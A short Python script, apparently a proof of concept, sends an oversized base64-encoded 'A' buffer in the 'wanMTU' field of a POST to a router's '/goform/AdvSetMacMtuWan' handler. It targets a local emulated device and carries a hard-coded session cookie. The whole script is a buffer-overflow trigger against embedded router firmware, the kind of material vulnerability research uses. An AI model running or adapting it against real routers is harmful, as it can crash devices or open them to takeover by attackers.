import requests, base64, sys
n = int(sys.argv[1]) if len(sys.argv) > 1 else 4096
payload = base64.b64encode(b'A'*n).decode()
data = {
 'SET': 'erger',
 'wanMTU': payload,
 'wanSpeed': '200', 'wanSpeed2': '300',
 'cloneType': 't', 'cloneType2': 'tt',
 'mac': '192.168.2.3', 'mac2': '192.168.3.4',
}
h = {'Cookie': 'password=452b97084f53fd461f33687a27a21f4dpxatgb',
     'Referer': 'http://192.168.0.1/wan.asp', 'User-Agent': 'Mozilla/5.0'}
try:
    r = requests.post('http://127.0.0.1:8080/goform/AdvSetMacMtuWan', data=data, headers=h, timeout=8)
    print('raw', n, 'b64', len(payload), 'status', r.status_code, 'body', r.text[:200])
except Exception as e:
    print('raw', n, type(e).__name__, e)
